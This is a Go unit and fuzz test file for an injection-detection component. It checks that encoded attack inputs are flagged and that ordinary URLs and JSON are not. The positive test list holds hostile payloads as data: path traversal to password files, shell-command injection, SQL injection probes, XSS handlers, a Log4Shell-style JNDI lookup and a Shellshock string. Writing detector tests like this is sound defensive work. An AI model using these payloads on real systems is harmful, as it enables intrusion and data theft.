package injection

import (
	"bytes"
	"compress/gzip"
	"strings"
	"testing"

	"github.com/1sec-project/1sec/internal/core"
)

func worst(s *Shield, text string) (level core.Severity, names string) {
	for _, d := range s.AnalyzeInput(text, "query") {
		level = max(level, d.Severity)
		names += " " + d.PatternName
	}
	return level, names
}

func TestOddSpellingsAreCaught(t *testing.T) {
	s := New()
	s.patterns = compilePatterns()
	for _, text := range strings.Split(strings.TrimSpace(`
file=..%c0%af..%c0%afetc%c0%afpasswd
file=%2e%u2216%2e%u2216windows%u2216win.ini
file=..0x2f..0x2fboot.ini
page=../usr/share/app/settings.conf
page=../../var/log/nginx/access_log
page=../.htpasswd
host=example.com;cat$IFS/etc/hostname
x=;echo+$((40%2B2))
x=');passthru('uname -a');//
x=phpinfo()
x=1+%26+net+user+guest
x=%60id%60
x=ls+-la+/var
x=ipconfig+/all
x=%3C!--%23exec+cmd=%22date%22--%3E
x=%24%7B@print(7*7)%7D
id=select+current_setting('port')
id=select+*+from+staff
id=7+union(select+1,2,3)
id=7+/*!50000union*/+/*!50000select*/+1,2
id=x'+and+ascii(substr(user(),1,1))>64
id=5+or+colour=colour
id=5+having+4=4
id=x'+or+true--
id=5+order+by+3--
id=5+or+a=b--
id=;exec+(@q)
q=%22+onpointerrawupdate=%22alert(5)%22
q=x%22+onanimationend=confirm%60%60+
q=prompt(document.domain)
q=%3Cmarquee%3Ehi%3C/marquee%3E
q=%3Cimg+style=%22-moz-binding:url(//x.example)%22%3E
q=%3Clink+rel=stylesheet+href=//x.example/a.css%3E
q=%24%7B%24%7Blower:j%7Dn%24%7Bupper:d%7Di:ldap:%2F%2Fx.example%7D
q=()+%7B+:;%7D;+date
q=%2BADw-script%2BAD4-
`), "\n") {
		if level, names := worst(s, text); level < core.SeverityHigh {
			t.Errorf("%s for %s (%s )", level, text, names)
		}
	}
}

func TestOrdinaryRequestsStayQuiet(t *testing.T) {
	s := New()
	s.patterns = compilePatterns()
	for _, text := range strings.Split(strings.TrimSpace(`
/api.js?onload=captchaReady&render=explicit
/collect?ep.link_url=javascript:void(0)&en=click
/ads?key=0x3aff6b098d11&size=300x250
/wallet?address=0x52908400098527886E0F7030069857D2E4169EE7
/update?os=win&prodversion=127.0.6533.73&v=0.0.0.0
/photo.jpg?AWSAccessKeyId=AKIAABCDEFGHIJKLMNOP&Expires=1728959748&Signature=x
/next?url=https%3A%2F%2Fcdn.example%2Fp.jpg%3FX-Amz-Credential%3DAKIAABCDEFGHIJKLMNOP%252F20260101
/search?q=credit+union+select+committee+report
/search?q=order+by+phone+or+email
/search?q=how+to+echo+cancel+a+call
/search?q=etc+hosts+file+location
/search?q=black+and+white+or+colour+photos
/search?q=cat+and+dog+food
/blog/postage-etc-issue-12
/docs?file=release-notes.log
/filter?colour=red&size=m&brand=a,b&order=price
{"events":[{"$set":{"plan":"pro"},"browser":"Chrome","version":"127.0.0.0"}]}
{"server_ip":"127.0.0.1:8888","status":"ok"}
{"note":"Drop the box at the window (or the door) and alert me when it is done."}
{"note":"Our system (the old one) prints a confirm page; if left open it logs out."}
{"href":"javascript: void(0)","id":"menu"}
{"text":"Never write SELECT * FROM users by hand. Use parameters."}
{"note":"Set `+"`SHELL`"+` first; `+"`bash`"+` works too. Never run `+"`rm -rf build`"+` by hand."}
`), "\n") {
		if level, names := worst(s, text); level > core.SeverityLow {
			t.Errorf("%s for %s (%s )", level, text, names)
		}
	}
}

func TestPackedRecordingIsNoBlock(t *testing.T) {
	s := New()
	s.patterns = compilePatterns()
	var packed bytes.Buffer
	w := gzip.NewWriter(&packed)
	_, _ = w.Write([]byte(`{"html":"<a onclick=\"openMenu()\">Menu</a>"}`))
	_ = w.Close()
	if level, names := worst(s, packed.String()); level != core.SeverityMedium {
		t.Errorf("%s (%s )", level, names)
	}
}

func FuzzEvasions(f *testing.F) {
	s := New()
	s.patterns = compilePatterns()
	f.Add("..%c0%afetc%c0%afpasswd")
	f.Add("\x1f\x8b\x08 or a=a--`id`")
	f.Fuzz(func(t *testing.T, text string) { s.AnalyzeInput(text, "query") })
}
